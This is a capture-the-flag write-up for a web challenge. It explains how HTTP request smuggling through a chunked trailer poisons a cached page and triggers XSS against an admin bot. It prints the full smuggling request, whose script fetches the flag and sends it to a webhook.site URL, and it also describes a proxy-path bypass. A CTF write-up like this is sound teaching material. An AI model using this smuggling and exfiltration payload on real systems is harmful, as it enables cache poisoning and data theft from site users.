# Silk Road

Flag : ` nite{t0ld_y0u_a_v3ry_simple_xss_cha11eng3}`

## TL;DR

- The proxy parses chunked requests and forwards them to the backend
- we cam sending a chunked request with a Content-Length: 0 trailer, we can make the proxy forward a req containing smuggled HTTP requests while telling the backend the outer request body length is 0
- The backend consumes the empty outer request, leaving our smuggled POST /preview request in the queue
- The next proxied request reads the smuggled response because `/view/<ticket>` responses are cacheable, this poisons the cached view.
- Make the admin bot visit the poisoned `/view/<ticket>` executes XSS and get flag


## Code analysis

- so `proxy.py` was not given in the handout
- in `app.py` we can see `/preview` is vulnerable to xss
```py
@app.post("/preview")
def internal_preview():
    html = request.get_data()

    return Response(
        html,
        status=200,
        content_type="text/html; charset=utf-8"
    )
```
- but if we go on the website at `/preview` it is blocked by the proxy, so we need to find a way to send a xss payload here.

- Also if we analyze something that `/view/<ticket>` is getting cached so if we request a cache twice we could see `x-cache: HIT`

- another thing to notice was that chunked requests were allowed, and as chunked request allows trailers we could use that to smuggle a request and get `/preview`
- now that we have all vulns we can chain them together.

## Exploit

- proxy sees Transfer-Encoding: chunked and reads the chunked body.
- The chunk data contains a smuggled HTTP request which has the payload :
```http
POST /upload HTTP/1.1
Host: localhost
Content-Type: application/json
Transfer-Encoding: chunked
Trailer: Content-Length

d2
POST /preview HTTP/1.1
Host: localhost
Content-Type: text/html
Content-Length: 210

<html><body><script>fetch("/flag").then(r=>r.text()).then(f=>{fetch("https://webhook.site/testidk?f="+encodeURIComponent(f))})</script></body></html>
0
Content-Length: 0
```
- it forwards the request during forwarding it includes a Content Length derived from the forwarded body, but then processes trailers.
- The trailer `Content-Length: 0` over`writes the real content length.
- the backend receives a request whose final Content Length is 0, so it treats the POST body as empty.
- The smuggled bytes are not consumed as body data; they remain in a type of queue and are taken as the next request.

## Unintended Solve

a lot of players found an unintended way to bypass the `/preview` block by using smth like this `a://x/preview`, how this worked was :

http://host/preview  - /preview   (blocked)

but if someone did

POST a://x/preview - this went through and then they were able to directly execute XSS

